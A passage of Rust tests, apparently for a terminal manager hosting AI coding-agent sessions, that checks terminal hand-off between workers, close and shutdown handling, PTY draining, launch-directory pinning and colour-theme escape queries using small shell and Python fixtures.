            thread::park();
        }
    }

    struct Cleanup {
        daemon: Option<std::process::Child>,
        records: Vec<crate::terminal::holder::Record>,
    }
    impl Drop for Cleanup {
        fn drop(&mut self) {
            if let Some(child) = self.daemon.as_mut() {
                let _ = child.kill();
                let _ = child.wait();
            }
            for record in &self.records {
                if record.holder.is_current() {
                    // Exact start identity was checked, and this test alone owns the holder.
                    unsafe {
                        libc::kill(record.holder.pid, libc::SIGKILL);
                    }
                }
            }
        }
    }
    let directory = tempdir().unwrap();
    let holders = directory
        .path()
        .join(crate::instance::runtime_subdirectory())
        .join("holders");
    let mut cleanup = Cleanup {
        daemon: None,
        records: Vec::new(),
    };
    for stage in 0..3 {
        cleanup.daemon = Some(std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "terminal::worker::tests::completed_worker_survives_two_daemon_crashes_without_relaunching", "--nocapture"])
            .env_clear().env("PATH", "/usr/bin:/bin").env("HOME", directory.path())
            .env("XDG_RUNTIME_DIR", directory.path()).env(FIXTURE, directory.path())
            .env(STAGE, stage.to_string()).spawn().unwrap());
        let deadline = Instant::now() + Duration::from_secs(15);
        if stage == 2 {
            loop {
                if let Some(status) = cleanup.daemon.as_mut().unwrap().try_wait().unwrap() {
                    assert!(status.success());
                    break;
                }
                assert!(
                    Instant::now() < deadline,
                    "completed cleanup did not finish"
                );
                thread::sleep(Duration::from_millis(10));
            }
        } else {
            while !directory.path().join(format!("ready-{stage}")).exists() {
                assert!(
                    cleanup
                        .daemon
                        .as_mut()
                        .unwrap()
                        .try_wait()
                        .unwrap()
                        .is_none()
                );
                assert!(
                    Instant::now() < deadline,
                    "completed worker did not become ready"
                );
                thread::sleep(Duration::from_millis(10));
            }
            let records = crate::terminal::holder::discover(
                &holders,
                &crate::daemon::read_boot_id().unwrap(),
            )
            .unwrap();
            assert_eq!(records.len(), 1);
            if stage == 0 {
                cleanup.records = records.clone();
            }
            assert_eq!(records[0], cleanup.records[0]);
            cleanup.daemon.as_mut().unwrap().kill().unwrap();
            cleanup.daemon.as_mut().unwrap().wait().unwrap();
        }
        cleanup.daemon = None;
    }
    assert_eq!(
        fs::read_to_string(directory.path().join("launches")).unwrap(),
        "launched\n"
    );
    assert!(
        crate::terminal::holder::discover(&holders, &crate::daemon::read_boot_id().unwrap())
            .unwrap()
            .is_empty()
    );
}

#[test]
fn a_carried_terminal_keeps_its_process_and_screen_for_a_successor() {
    let directory = tempdir().unwrap();
    let socket = directory.path().join("holder.sock");
    let session = shell_session(
        "printf '\\033]2;carried title\\007'; echo before; \
             read line; echo \"after:$line\"; read line",
    );
    let first = TerminalHandle::spawn(session.clone(), TerminalConfig::default(), |_| {}).unwrap();
    let before = wait_for_text(&first, "before");
    let carried = first.carry(socket.clone()).unwrap();
    assert_eq!(carried.size.columns, TerminalConfig::default().columns);
    // The worker is gone; the terminal's process is not.
    assert!(first.is_completed());
    assert!(first.input("lost?").is_err());

    let config = TerminalConfig {
        adoption: Some(socket.clone()),
        ..TerminalConfig::default()
    };
    let second = TerminalHandle::spawn(session, config, |_| {}).unwrap();
    assert_eq!(wait_for_text(&second, "before"), before);
    second.input(b"hello\n".to_vec()).unwrap();
    wait_for_text(&second, "after:hello");
    let events: Vec<_> = second.events().try_iter().collect();
    assert!(
        events.contains(&TerminalEvent::TitleChanged("carried title".into())),
        "{events:?}"
    );
    assert!(!socket.exists());
    second.shutdown().unwrap();
}

#[test]
fn a_terminal_carried_partway_through_a_sequence_finishes_it() {
    let directory = tempdir().unwrap();
    let socket = directory.path().join("holder.sock");
    let session = shell_session(
        "stty -echo; printf 'before\\033]2;carried ti'; \
             read line; printf 'tle\\007after'; read line",
    );
    let first = TerminalHandle::spawn(session.clone(), TerminalConfig::default(), |_| {}).unwrap();
    wait_for_text(&first, "before");
    first.carry(socket.clone()).unwrap();
    let config = TerminalConfig {
        adoption: Some(socket),
        ..TerminalConfig::default()
    };
    let second = TerminalHandle::spawn(session, config, |_| {}).unwrap();
    second.input(b"\n".to_vec()).unwrap();
    wait_for_text(&second, "beforeafter");
    let events: Vec<_> = second.events().try_iter().collect();
    assert!(
        events.contains(&TerminalEvent::TitleChanged("carried title".into())),
        "{events:?}"
    );
    second.shutdown().unwrap();
}

#[test]
fn a_carried_terminal_keeps_receiving_conversation_reports_from_its_original_process() {
    if isolated_retirement_worker_case() {
        return;
    }
    let runtime = crate::daemon::RuntimePaths::discover().unwrap().directory;
    crate::secure_file::prepare_private_directory(&runtime).unwrap();
    let terminal_env = runtime.join("terminal-env");
    let holder_socket = runtime.join("carried-holder");
    let mut session = shell_session(
        "printf '%s\\n' \"$CAGENTS_CONVERSATION_SOCKET\" \"$CAGENTS_CONVERSATION_TOKEN\" \
         > \"$REPORT_TEST_ENV\"; read line",
    );
    session.launch.environment.insert(
        "REPORT_TEST_ENV".into(),
        terminal_env.to_str().unwrap().into(),
    );
    let start = |config| {
        let (_commands, receiver) = command_channel(1);
        let (events, _receiver) = crossbeam_channel::unbounded();
        let published = Arc::new(PublishedState::new(true, Arc::new(|_| {})));
        Worker::start(session.clone(), config, None, receiver, events, published)
            .unwrap()
            .0
    };
    let mut first = start(TerminalConfig::default());
    let process = crate::terminal::holder::Process::read(first.child.pid()).unwrap();
    crate::test_timing::eventually("the original terminal's report environment", || {
        fs::read_to_string(&terminal_env).is_ok_and(|value| value.lines().count() == 2)
    });
    let environment = fs::read_to_string(terminal_env).unwrap();
    let mut lines = environment.lines();
    let report_socket = std::path::Path::new(lines.next().unwrap());
    let token = lines.next().unwrap();
    assert!(!token.is_empty());
    let sender = std::os::unix::net::UnixDatagram::unbound().unwrap();
    let send = |source, session_id| {
        let report = serde_json::json!({
            "token": token,
            "pid": process.pid,
            "start": process.start,
            "provider": crate::agent::Provider::Claude,
            "account": runtime.join("claude"),
            "sent_at": std::time::SystemTime::now(),
            "hook": {
                "hook_event_name": "SessionStart",
                "source": source,
                "session_id": session_id,
            },
        });
        let bytes = serde_json::to_vec(&report).unwrap();
        crate::descriptor::with_socket_address(report_socket, |address| {
            sender.send_to(&bytes, address)
        })
        .map(|_| reports::Report::decode(&bytes, uuid::Uuid::parse_str(token).unwrap()).unwrap())
    };
    assert!(first.carry(&runtime.join("missing/holder")).is_err());
    let started = send("startup", "a1b2c3d4-2222-4111-8111-123456789aaa").unwrap();
    assert_eq!(
        first.conversation_reports.as_ref().unwrap().latest(),
        [started]
    );

    first.carry(&holder_socket).unwrap();
    drop(first);

    let cleared = send("clear", "a1b2c3d4-2222-4111-8111-123456789abc");
    let second = start(TerminalConfig {
        adoption: Some(holder_socket),
        ..TerminalConfig::default()
    });
    assert_eq!(
        crate::terminal::holder::Process::read(second.child.pid()).unwrap(),
        process
    );
    let cleared = cleared.expect("the original report socket must survive carry");
    let inbox = second.conversation_reports.as_ref().unwrap();
    assert_eq!(inbox.latest(), [cleared]);

    let resumed = send("resume", "a1b2c3d4-2222-4111-8111-123456789def").unwrap();
    assert_eq!(inbox.latest(), [resumed]);
    drop(second);
    assert!(!report_socket.exists());
}

#[test]
fn a_terminal_that_cannot_be_carried_keeps_running_here() {
    let directory = tempdir().unwrap();
    let session = shell_session("echo before; read line; echo \"after:$line\"; read line");
    let handle = TerminalHandle::spawn(session, TerminalConfig::default(), |_| {}).unwrap();
    handle.set_shutdown_budget_for_test(ShutdownBudget::PATIENT);
    wait_for_text(&handle, "before");
    let unreachable = directory.path().join("missing").join("holder.sock");
    assert!(handle.carry(unreachable).is_err());
    assert!(!handle.is_completed());
    handle.input(b"still here\n".to_vec()).unwrap();
    wait_for_text(&handle, "after:still here");
    handle.shutdown().unwrap();
}

#[test]
fn omp_display_title_drops_lifecycle_animation_but_preserves_labels() {
    use crate::agent::{Activity, Provider};
    let title = |value: &str| {
        canonical_agent_title(
            value,
            Provider::Omp
                .activity_from_title(value)
                .map(|state| Activity::new(Provider::Omp, state)),
        )
    };
    assert_eq!(title("π ⠋ project"), title("π ⠙ project"));
    assert_eq!(title("π > project"), "π project");
    assert_eq!(title("π ! renamed"), "π renamed");
    assert_eq!(title("custom title"), "custom title");
    assert_eq!(canonical_agent_title("π ⠋ project", None), "π ⠋ project");
}

#[test]
fn changing_parser_theme_preserves_truecolor_and_osc_overrides_and_queries() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 8,
        rows: 2,
        max_scrollback: 0,
    })
    .unwrap();
    let replies = Rc::new(RefCell::new(Vec::new()));
    terminal
        .on_pty_write({
            let replies = Rc::clone(&replies);
            move |_, bytes| replies.borrow_mut().extend_from_slice(bytes)
        })
        .unwrap();
    apply_theme(&mut terminal, TerminalTheme::Dark).unwrap();
    // A truecolor that reads at the minimum text contrast on both themes'
    // backgrounds, so neither capture lifts it.
    terminal.vt_write(b"\x1b[38;2;52;120;190mT\x1b[0mD\x1b[31mR\x1b[0m");
    let mut visual = VisualResources::new().unwrap();
    let dark = visual
        .capture(
            &terminal,
            1,
            true,
            None,
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap()
        .unwrap();
    terminal.vt_write(b"\x1b]10;?\x07\x1b]11;?\x07\x1b]4;1;?\x07");
    let dark_queries = std::mem::take(&mut *replies.borrow_mut());
    apply_theme(&mut terminal, TerminalTheme::Light).unwrap();
    let light = visual
        .capture(
            &terminal,
            2,
            true,
            None,
            crate::terminal::TerminalMinimumContrast::default(),
        )
        .unwrap()
        .unwrap();
    let truecolor = dark.lines[0].cells[0].foreground;
    assert_eq!(
        (truecolor.red, truecolor.green, truecolor.blue),
        (52, 120, 190)
    );
    assert_eq!(truecolor, light.lines[0].cells[0].foreground);
    assert_ne!(
        dark.lines[0].cells[1].foreground,
        light.lines[0].cells[1].foreground
    );
    assert_ne!(
        dark.lines[0].cells[2].foreground,
        light.lines[0].cells[2].foreground
    );
    terminal.vt_write(b"\x1b]10;?\x07\x1b]11;?\x07\x1b]4;1;?\x07");
    let light_queries = std::mem::take(&mut *replies.borrow_mut());
    assert!(!light_queries.is_empty());
    assert_ne!(dark_queries, light_queries);
    terminal.vt_write(b"\x1b]10;#123456\x07\x1b]11;#345678\x07\x1b]4;1;#56789a\x07");
    terminal.vt_write(b"\x1b]10;?\x07\x1b]11;?\x07\x1b]4;1;?\x07");
    let overridden = std::mem::take(&mut *replies.borrow_mut());
    apply_theme(&mut terminal, TerminalTheme::SolarizedDark).unwrap();
    terminal.vt_write(b"\x1b]10;?\x07\x1b]11;?\x07\x1b]4;1;?\x07");
    assert_eq!(*replies.borrow(), overridden);
    terminal.vt_write(b"\x1b]110\x07\x1b]111\x07\x1b]104;1\x07");
    assert_eq!(
        terminal.fg_color().unwrap(),
        terminal.default_fg_color().unwrap()
    );
    assert_eq!(
        terminal.bg_color().unwrap(),
        terminal.default_bg_color().unwrap()
    );
    assert_eq!(
        terminal.color_palette().unwrap().get(PaletteIndex::RED),
        terminal
            .default_color_palette()
            .unwrap()
            .get(PaletteIndex::RED)
    );
}

fn capture_worker() -> (Worker, Receiver<TerminalEvent>) {
    let recipe = LaunchRecipe {
        unset_environment: Default::default(),
        program: "/usr/bin/true".into(),
        arguments: Vec::new(),
        working_directory: PathBuf::from("/"),
        environment: BTreeMap::new(),
    };
    capture_worker_for(recipe)
}

fn capture_worker_for(recipe: LaunchRecipe) -> (Worker, Receiver<TerminalEvent>) {
    capture_worker_with(recipe, TerminalConfig::default())
}

fn capture_worker_with(
    recipe: LaunchRecipe,
    config: TerminalConfig,
) -> (Worker, Receiver<TerminalEvent>) {
    let session = TerminalSession {
        owned_codex_listener: None,
        recovery_origin: None,
        predecessor: None,
        id: crate::model::TerminalId::new(),
        launch: recipe.clone(),
        transcript_path: None,
        resume_hint: None,
        continuity: crate::model::TerminalContinuity::RelaunchAvailable {
            recipe,
            last_exit: None,
        },
    };
    let (_tx, commands) = command_channel(1);
    let (events, receiver) = crossbeam_channel::unbounded();
    let published = Arc::new(PublishedState::new(true, Arc::new(|_| {})));
    (
        Worker::start(session, config, None, commands, events, published)
            .unwrap()
            .0,
        receiver,
    )
}

#[test]
fn terminal_handle_exposes_only_the_live_original_launch_pin_and_clones_keep_it_open() {
    let directory = tempfile::tempdir().unwrap();
    let original = directory.path().join("launch");
    let moved = directory.path().join("moved");
    std::fs::create_dir(&original).unwrap();
    let recipe = LaunchRecipe {
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), "echo PIN_HANDLE_READY; read line".into()],
        working_directory: original.clone(),
        environment: BTreeMap::new(),
        unset_environment: Default::default(),
    };
    let session = TerminalSession {
        owned_codex_listener: None,
        recovery_origin: None,
        predecessor: None,
        id: TerminalId::new(),
        launch: recipe.clone(),
        transcript_path: None,
        resume_hint: None,
        continuity: crate::model::TerminalContinuity::RelaunchAvailable {
            recipe,
            last_exit: None,
        },
    };
    let handle = TerminalHandle::spawn(session, TerminalConfig::default(), |_| {}).unwrap();
    // Startup success itself guarantees installation; no later path lookup.
    let (identity, file) = handle.pinned_launch_directory().unwrap();
    wait_for_text(&handle, "PIN_HANDLE_READY");
    std::fs::rename(&original, &moved).unwrap();
    std::fs::create_dir(&original).unwrap();
    let (again, cloned) = handle.pinned_launch_directory().unwrap();
    assert_eq!(again, identity);
    assert!(Arc::ptr_eq(&file, &cloned));
    assert_ne!(
        crate::agent_execution::DirectoryIdentity::from_metadata(
            &std::fs::metadata(&original).unwrap()
        ),
        identity
    );
    assert_ne!(
        unsafe { libc::fcntl(file.as_raw_fd(), libc::F_GETFD) } & libc::FD_CLOEXEC,
        0
    );
    handle.input(b"\n").unwrap();
    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    while !handle.is_completed() {
        assert!(std::time::Instant::now() < deadline);
        thread::sleep(Duration::from_millis(10));
    }
    assert!(handle.pinned_launch_directory().is_err());
    handle.shutdown().unwrap();
    drop(handle);
    drop(cloned);
    assert_eq!(
        crate::agent_execution::DirectoryIdentity::from_metadata(&file.metadata().unwrap()),
        identity
    );
}

#[test]
fn launch_pin_refuses_kernel_exit_before_worker_completion_publication() {
    let (mut worker, events) = capture_worker_for(LaunchRecipe {
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), "read line; echo ROOT_EXIT_DONE".into()],
        working_directory: PathBuf::from("/"),
        environment: BTreeMap::new(),
        unset_environment: Default::default(),
    });
    let (commands, receiver) = command_channel(1);
    worker.commands = receiver;
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events,
            published: Arc::clone(&worker.published),
            worker: joins::JoinOwner::empty(Arc::clone(&worker.published)),
        }),
    };
    assert!(handle.pinned_launch_directory().is_ok());
    let (_, original) = handle.inner.published.launch_directory.get().unwrap();
    assert_ne!(
        // SAFETY: F_GETFD takes no pointer and reads a descriptor the pin owns.
        unsafe { libc::fcntl(original.exit_readiness().as_raw_fd(), libc::F_GETFD) }
            & libc::FD_CLOEXEC,
        0
    );
    // The actual event loop is deliberately not running. The shell exits
    // naturally while its queued exit report cannot publish Completed.
    worker.writer.write_all(b"continue\n").unwrap();
    assert!(worker.child.exited_within(Duration::from_secs(5)).unwrap());
    assert!(!handle.is_completed());
    assert!(
        !handle
            .inner
            .published
            .shutdown_requested
            .load(Ordering::Acquire)
    );
    assert!(
        handle
            .pinned_launch_directory()
            .unwrap_err()
            .contains("original root")
    );
    worker.run();
    assert!(handle.is_completed());
    assert!(handle.shutdown().is_ok());
}

#[test]
fn checked_close_reconciles_queued_natural_root_exit() {
    use super::super::ipc::TerminalCloseResult;

    // Own the actual worker without starting its event loop. The shell
    // blocks until its original root identity and PTY have been captured.
    let (worker, events) = capture_worker_for(LaunchRecipe {
        program: "/bin/sh".into(),
        arguments: vec![
            "-c".into(),
            "read line; printf 'CLOSE_FINAL_OUTPUT\\n'; exit 7".into(),
        ],
        working_directory: PathBuf::from("/"),
        environment: BTreeMap::new(),
        unset_environment: Default::default(),
    });
    struct Cleanup(Option<Worker>);
    impl Drop for Cleanup {
        fn drop(&mut self) {
            if let Some(worker) = &self.0 {
                // Failure before run() still releases this exact owned
                // root through its pidfd. The fixture starts no children.
                let _ = worker.child.force_kill();
            }
        }
    }
    let mut cleanup = Cleanup(Some(worker));
    let worker = cleanup.0.as_mut().unwrap();
    assert!(worker.child_identity.is_some());
    let (commands, receiver) = command_channel(1);
    worker.commands = receiver;
    let handle = TerminalHandle {
        inner: Arc::new(HandleInner {
            commands,
            events,
            published: Arc::clone(&worker.published),
            worker: joins::JoinOwner::empty(Arc::clone(&worker.published)),
        }),
    };

    worker.writer.write_all(b"release\n").unwrap();
    // This is the holder's real report, sent only after it reaped the
    // original root. Relay the same value rather than inventing an exit.
    let report = worker
        .child_exit_rx
        .recv_deadline(Instant::now() + Duration::from_secs(5))
        .unwrap();
    assert_eq!(report.as_ref().unwrap().as_ref().unwrap().exit_code(), 7);
    assert!(!worker.child.unreaped());
    assert!(!handle.is_completed());
    let (relay, original_exit) = crossbeam_channel::bounded(1);
    relay.send(report).unwrap();
    worker.child_exit_rx = original_exit;
    let (reply, outcome) = crossbeam_channel::bounded(1);
    handle
        .try_command(Command::CloseChecked {
            allow_active: true,
            deadline: Instant::now() + Duration::from_secs(5),
            reply,
        })
        .unwrap();
    assert!(
        handle
            .inner
            .published
            .priority_close
            .lock()
            .unwrap()
            .is_some()
    );

    // Production takes priority_close before its pending ChildExit. The
    // root is already reaped, but its output and completion are not yet
    // consumed. Checked close must reconcile that real pending exit.
    cleanup.0.take().unwrap().run();
    let closed = outcome.recv_deadline(Instant::now() + Duration::from_secs(1));
    let completed = handle.is_completed();
    let final_screen = handle.snapshot();
    let final_events: Vec<_> = handle.events().try_iter().collect();
    // Drop the completed worker's retained holder before asserting the
    // old failing result, so a red regression leaves no fixture process.
    drop(handle);
    drop(cleanup);

    assert!(
        completed,
        "actual exit and PTY drain must complete teardown"
    );
    assert!(final_screen.lines.iter().any(|line| {
        line.cells
            .iter()
            .map(|cell| cell.text.as_str())
            .collect::<String>()
            .contains("CLOSE_FINAL_OUTPUT")
    }));
    assert_eq!(
        final_events
            .iter()
            .filter(|event| matches!(
                event,
                TerminalEvent::Completed {
                    exit_code: 7,
                    signal: None,
                    intentional: false,
                }
            ))
            .count(),
        1,
        "close must preserve the actual unintentional exit result"
    );
    assert!(
        matches!(closed, Ok(TerminalCloseResult::Closed)),
        "the original root's queued natural exit must be reconciled: {closed:?}"
    );
}

#[test]
fn deferred_close_requires_the_actual_exit_report_and_pty_eof() {
    use super::super::ipc::TerminalCloseResult;

    // Withhold a real report, withhold real EOF, then lose the report
    // channel. No case invents a process status or a PTY completion.
    for missing in 0..3 {
        let (mut worker, events) = capture_worker_for(LaunchRecipe {
            program: "/bin/sh".into(),
            arguments: vec!["-c".into(), "read line; printf 'drained'; exit 7".into()],
            working_directory: "/".into(),
            environment: Default::default(),
            unset_environment: Default::default(),
        });
        let (commands, receiver) = command_channel(1);
        worker.commands = receiver;
        let handle = TerminalHandle {
            inner: Arc::new(HandleInner {
                commands,
                events,
                published: worker.published.clone(),
                worker: joins::JoinOwner::empty(worker.published.clone()),
            }),
        };
        worker.writer.write_all(b"release\n").unwrap();
        let report = worker
            .child_exit_rx
            .recv_deadline(Instant::now() + Duration::from_secs(5))
            .unwrap();
        assert_eq!(report.as_ref().unwrap().as_ref().unwrap().exit_code(), 7);
        assert!(!worker.child.unreaped());
        let (exit_relay, exits) = crossbeam_channel::bounded(1);
        worker.child_exit_rx = exits;
        let mut withheld_report = Some(report);
        if missing == 1 {
            exit_relay.send(withheld_report.take().unwrap()).unwrap();
        }
        let mut messages = Vec::new();
        loop {
            let message = worker
                .pty_rx
                .recv_deadline(Instant::now() + Duration::from_secs(5))
                .unwrap();
            let eof = matches!(message, PtyMessage::Eof);
            assert!(
                eof || matches!(message, PtyMessage::Bytes(_)),
                "unexpected fixture PTY error"
            );
            messages.push(message);
            if eof {
                break;
            }
        }
        let (pty_relay, pty) = crossbeam_channel::bounded(messages.len() + 1);
        let mut withheld_eof = None;
        for message in messages {
            if missing == 1 && matches!(message, PtyMessage::Eof) {
                withheld_eof = Some(message);
            } else {
                pty_relay.send(message).unwrap();
            }
        }
        worker.pty_rx = pty;
        let exit_relay = (missing != 2).then_some(exit_relay);
        // For the lost-channel case, dropping the real report sender is
        // evidence of failure; the held successful report is not reused.
        let withheld_report = (missing == 0).then_some(withheld_report).flatten();
        let deadline = Instant::now() + Duration::from_millis(100);
        let (reply, outcome) = crossbeam_channel::bounded(1);
        handle
            .try_command(Command::CloseChecked {
                allow_active: true,
                deadline,
                reply,
            })
            .unwrap();
        let observer = handle.clone();
        let (refusal, was_completed, fence_released, received_at) = thread::scope(|scope| {
            let release = scope.spawn(move || {
                let refusal = outcome.recv_deadline(deadline + Duration::from_secs(5));
                let received_at = Instant::now();
                let was_completed = observer.is_completed();
                let fence_released = !observer.inner.published.input_order.lock().unwrap().handoff;
                // Always release the actual held fact before assertions,
                // including if an incorrect implementation replied early.
                if let Some(report) = withheld_report {
                    let _ = exit_relay.unwrap().send(report);
                }
                if let Some(eof) = withheld_eof {
                    let _ = pty_relay.send(eof);
                }
                (refusal, was_completed, fence_released, received_at)
            });
            worker.run();
            release.join().unwrap()
        });
        let completed = handle.is_completed();
        let events: Vec<_> = handle.events().try_iter().collect();
        drop(handle);
        assert!(
            matches!(refusal, Ok(TerminalCloseResult::Unconfirmed { .. })),
            "{refusal:?}"
        );
        assert!(!was_completed, "neither missing fact permits completion");
        assert!(
            fence_released,
            "a refused natural close must restore its own admission fence"
        );
        if missing < 2 {
            assert!(
                received_at >= deadline,
                "the request retained its original deadline"
            );
            assert!(
                completed,
                "releasing both actual facts permits natural completion"
            );
        } else {
            assert!(
                !completed,
                "a disconnected report cannot certify the root's result"
            );
            assert!(
                !events
                    .iter()
                    .any(|event| matches!(event, TerminalEvent::Completed { .. }))
            );
        }
    }
}

#[test]
fn natural_close_cannot_replace_a_sealed_destructive_close_obligation() {
    let (mut worker, events) = capture_worker_for(LaunchRecipe {
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), "read line; exit 7".into()],
        working_directory: "/".into(),
        environment: Default::default(),
        unset_environment: Default::default(),
    });
    worker.writer.write_all(b"release\n").unwrap();
    let report = worker
        .child_exit_rx
        .recv_deadline(Instant::now() + Duration::from_secs(5))
        .unwrap();
    assert_eq!(report.as_ref().unwrap().as_ref().unwrap().exit_code(), 7);
    let (relay, exits) = crossbeam_channel::bounded(1);
    relay.send(report).unwrap();
    worker.child_exit_rx = exits;
    // This state represents an outstanding family-kill proof. Even a
    // readable original pidfd cannot select the reversible natural route.
    worker.published.input_order.lock().unwrap().cleanup_sealed = true;
    worker.checked_close_started = true;
    let result = worker.begin_checked_close(true, Instant::now() + Duration::from_secs(1), true);
    let (_commands, inbox) = command_channel(1);
    worker.commands = inbox;
    let published = worker.published.clone();
    worker.run();
    assert!(matches!(
        result,
        CheckedClose::Finished(super::super::ipc::TerminalCloseResult::Unknown(_))
    ));
    assert!(!published.completed.load(Ordering::Acquire));
    assert!(matches!(
        *published.archive.lock().unwrap(),
        ArchivePhase::Live
    ));
    assert!(
        !events
            .try_iter()
            .any(|event| matches!(event, TerminalEvent::Completed { .. }))
    );
}

/// `sudo` runs its command as root, which refuses this user's signals. It
/// ignores the hangup here, and so outlives the shell.
#[cfg(target_os = "linux")]
#[test]
fn closing_a_terminal_running_something_as_another_user_asks_then_names_what_is_left() {
    use super::super::ipc::TerminalCloseResult;

    let (mut worker, _events) = capture_worker_for(LaunchRecipe {
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), "(trap '' HUP; exec sleep 60) & wait".into()],
        working_directory: "/".into(),
        environment: Default::default(),
        unset_environment: Default::default(),
    });
    let close = |worker: &mut Worker, allow_active| {
        let deadline = Instant::now() + Duration::from_secs(5);
        match worker.begin_checked_close(allow_active, deadline, true) {
            CheckedClose::Finished(result) => result,
            CheckedClose::AwaitNaturalExit => panic!("the job still runs"),
        }
    };
    let started = Instant::now() + Duration::from_secs(10);
    let job = loop {
        assert!(Instant::now() < started, "the job never started");
        let found = close_processes::inspect_session_processes(
            worker.child.pid(),
            Instant::now() + Duration::from_secs(5),
        );
        if let Some(job) = found.into_iter().find(|process| process.name == "sleep") {
            break job.process;
        }
        std::thread::sleep(Duration::from_millis(10));
    };
    close_processes::refuse_signals_for_test(Some(job.pid as u32));

    assert_eq!(close(&mut worker, false), TerminalCloseResult::Active);
    assert!(!worker.child.exited_within(Duration::ZERO).unwrap());
    let TerminalCloseResult::Unconfirmed { processes, .. } = close(&mut worker, true) else {
        panic!("a close cannot be confirmed while the job runs");
    };
    assert_eq!(
        processes
            .iter()
            .map(|process| (process.process, process.proved))
            .collect::<Vec<_>>(),
        [(job, true)]
    );
    assert!(worker.child.exited_within(Duration::ZERO).unwrap());
    assert!(
        worker.published.root_exited.load(Ordering::Acquire),
        "Unconfirmed close must publish root_exited once the root has exited"
    );
    assert!(!worker.checked_shutdown && !worker.checked_close_started);
    assert!(!worker.published.input_order.lock().unwrap().cleanup_sealed);

    // Once nothing refuses, closing again ends what is left.
    close_processes::refuse_signals_for_test(None);
    assert_eq!(close(&mut worker, true), TerminalCloseResult::Closed);
    assert!(worker.checked_shutdown);
}

#[test]
fn begin_checked_close_publishes_root_exited_when_already_exited() {
    let (mut worker, _events) = capture_worker_for(LaunchRecipe {
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), "exit 0".into()],
        working_directory: "/".into(),
        environment: Default::default(),
        unset_environment: Default::default(),
    });
    let deadline = Instant::now() + Duration::from_secs(5);
    while !worker.child.exited_within(Duration::ZERO).unwrap() {
        assert!(Instant::now() < deadline, "root did not exit");
        std::thread::sleep(Duration::from_millis(5));
    }
    assert!(
        !worker.published.root_exited.load(Ordering::Acquire),
        "handle_child_exit has not run yet"
    );
    let result = worker.begin_checked_close(true, Instant::now() + Duration::from_secs(5), true);
    assert!(matches!(result, CheckedClose::AwaitNaturalExit));
    assert!(
        worker.published.root_exited.load(Ordering::Acquire),
        "begin_checked_close must publish root_exited immediately when already exited"
    );
}

#[test]
fn proven_checked_shutdown_does_not_require_natural_pty_eof() {
    let (mut worker, events) = capture_worker_for(LaunchRecipe {
        program: "/bin/sh".into(),
        arguments: vec!["-c".into(), "read line".into()],
        working_directory: "/".into(),
        environment: Default::default(),
        unset_environment: Default::default(),
    });
    // Perform the actual frozen family kill. Neither the request nor the
    // input seal may manufacture its successful cleanup proof.
    let result = worker.begin_checked_close(true, Instant::now() + Duration::from_secs(5), true);
    let proved = worker.checked_shutdown && worker.checked_close_started;
    let (_pty, messages) = crossbeam_channel::bounded(1);
    worker.pty_rx = messages;
    let published = worker.published.clone();
    published.request_shutdown();
    worker.run();
    assert!(matches!(
        result,
        CheckedClose::Finished(super::super::ipc::TerminalCloseResult::Closed)
    ));
    assert!(proved && published.completed.load(Ordering::Acquire));
    assert_eq!(
        events
            .try_iter()
            .filter(|event| matches!(
                event,
                TerminalEvent::Completed {
                    intentional: true,
                    signal: Some(_),
                    ..
                }
            ))
            .count(),
        1
    );
}

// The fixture keeps reading and writing the inherited slave after its
// session leader exits. Darwin revokes that tty at leader exit.
#[cfg(target_os = "linux")]
#[test]
fn deferred_close_fences_older_input_during_final_query_backpressure() {
    if !std::path::Path::new("/usr/bin/python3").exists() {
        return;
    }
    for backpressured in [false, true] {
        let accepted = vec![
            b'x';
            if backpressured {
                admission::ORDINARY_BYTES
            } else {
                8
            }
        ];
        let script = format!(
            r#"
import os, select, signal, time, tty
tty.setraw(0)
# The session leader's exit must leave this fixture's PTY reader alive.
signal.signal(signal.SIGHUP, signal.SIG_IGN)
if os.fork(): os._exit(7)
os.write(1, b'\x1b[6n' * 64 + b'QUERY_FLOOD_END')
remaining = {size}
deadline = time.monotonic() + 5
while remaining and time.monotonic() < deadline:
    if not select.select([0], [], [], max(0, deadline-time.monotonic()))[0]: break
    data = os.read(0, min(remaining, 65536))
    if not data: break
    remaining -= len(data)
os.write(1, b'QUERY_READER_DONE')
os._exit(0)
"#,
            size = accepted.len()
        );
        let (mut worker, events) = capture_worker_for(LaunchRecipe {
            program: "/usr/bin/python3".into(),
            arguments: vec!["-c".into(), script],
            working_directory: "/".into(),
            environment: Default::default(),
            unset_environment: Default::default(),
        });
        let (_commands, inbox) = command_channel(1);
        worker.commands = inbox;
        let report = worker
            .child_exit_rx
            .recv_deadline(Instant::now() + Duration::from_secs(5))
            .unwrap();
        assert_eq!(report.as_ref().unwrap().as_ref().unwrap().exit_code(), 7);
        let (relay, exits) = crossbeam_channel::bounded(1);
        relay.send(report).unwrap();
        worker.child_exit_rx = exits;
        let storage = worker
            .published
            .input_storage
            .reserve(accepted.len(), 1)
            .unwrap();
        assert!(worker.pending_input.admit_bytes(
            &accepted,
            true,
            Some(admission::Permit::generated(storage))
        ));
        let deadline = Instant::now() + Duration::from_millis(200);
        let (reply, outcome) = crossbeam_channel::bounded(1);
        // The holder's tree would find the surviving child and stop it
        // (#7761). Where the tree cannot tell, Close waits for the PTY to
        // drain instead, which is the path under test.
        close_processes::fail_next_census_for_test();
        assert!(!worker.handle_command(Command::CloseChecked {
            allow_active: true,
            deadline,
            reply
        }));
        assert!(worker.natural_close.is_some());
        // These are real final VT queries from the surviving PTY child.
        // Reply admission must not flush older user input behind the fence.
        let mut final_queries = Vec::new();
        while !final_queries.ends_with(b"QUERY_FLOOD_END") {
            match worker
                .pty_rx
                .recv_deadline(deadline + Duration::from_secs(5))
                .unwrap()
            {
                PtyMessage::Bytes(bytes) => final_queries.extend_from_slice(&bytes),
                other => panic!("query child ended before its real query batch: {other:?}"),
            }
        }
        worker.process_output(final_queries);
        let prefix_preserved = worker.pending_input.front() == accepted;
        let writer_failed = worker.writer_failed;
        let blocked = worker.reply_pending();
        let retained_replies = worker
            .effects
            .borrow()
            .ordered
            .iter()
